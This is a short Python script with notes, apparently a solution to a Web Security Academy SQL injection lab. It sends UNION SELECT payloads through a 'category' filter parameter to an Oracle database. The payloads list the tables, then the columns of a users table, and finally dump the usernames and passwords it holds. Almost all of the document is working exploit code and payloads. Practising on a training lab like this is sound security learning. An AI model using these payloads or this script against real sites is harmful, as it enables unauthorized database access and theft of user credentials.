"""
Oracle query to get table names: SELECT table_name FROM all_tables
Oracle query to get column names: SELECT column_name FROM all_tab_columns WHERE table_name='USERS_JFYUUD'
Oracle query to get usernames and passwords: SELECT USERNAME_CYVLZU, PASSWORD_CJFGKP FROM USERS_JFYUUD
"""
import requests

session = requests.session()
base_url = 'https://0a2200b804be7c45800f0d7100e20081.web-security-academy.net/'
tables_payload = "' UNION SELECT table_name, null FROM all_tables -- "
columns_payload = "' UNION SELECT column_name, null from all_tab_columns WHERE table_name='USERS_JFYUUD' -- "
usernames_passwords_payload = "' UNION SELECT USERNAME_CYVLZU, PASSWORD_CJFGKP FROM USERS_JFYUUD -- "
response = session.get(base_url + 'filter?category=' + usernames_passwords_payload)
print(response.text)